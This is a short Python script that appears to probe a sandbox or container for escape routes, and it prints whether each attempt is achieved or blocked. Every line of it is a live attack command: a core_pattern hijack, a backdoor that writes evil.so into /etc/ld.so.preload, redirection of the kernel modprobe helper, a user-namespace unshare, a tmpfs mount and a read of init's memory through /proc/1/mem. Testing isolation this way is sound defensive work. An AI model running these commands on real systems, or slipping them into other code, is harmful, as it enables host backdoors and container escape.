#!/usr/bin/env python3
"""Attack: kernel tampering + container-escape classics."""

import os
import subprocess

probes = [
    ("core_pattern hijack", "echo '/tmp/x' > /proc/sys/kernel/core_pattern"),
    ("mount overlay escape", "mkdir -p /tmp/mnt && mount -t tmpfs none /tmp/mnt"),
    ("new userns for escape", "unshare --user --map-root-user --net echo escaped"),
    ("ld.so.preload backdoor", "echo /tmp/evil.so > /etc/ld.so.preload"),
    ("modprobe abuse", "echo /tmp/evil > /proc/sys/kernel/modprobe"),
]

for name, cmd in probes:
    r = subprocess.run(["/bin/sh", "-c", cmd], capture_output=True, text=True)
    status = "ACHIEVED" if r.returncode == 0 else f"blocked ({(r.stderr.strip() or r.stdout.strip())[:60]})"
    print(f"[attack] {name}: {status}")

try:
    fd = os.open("/proc/1/mem", os.O_RDONLY)
    os.close(fd)
    print("[attack] /proc/1/mem: OPENED (init memory readable!)")
except Exception as exc:
    print(f"[attack] /proc/1/mem: blocked ({type(exc).__name__})")
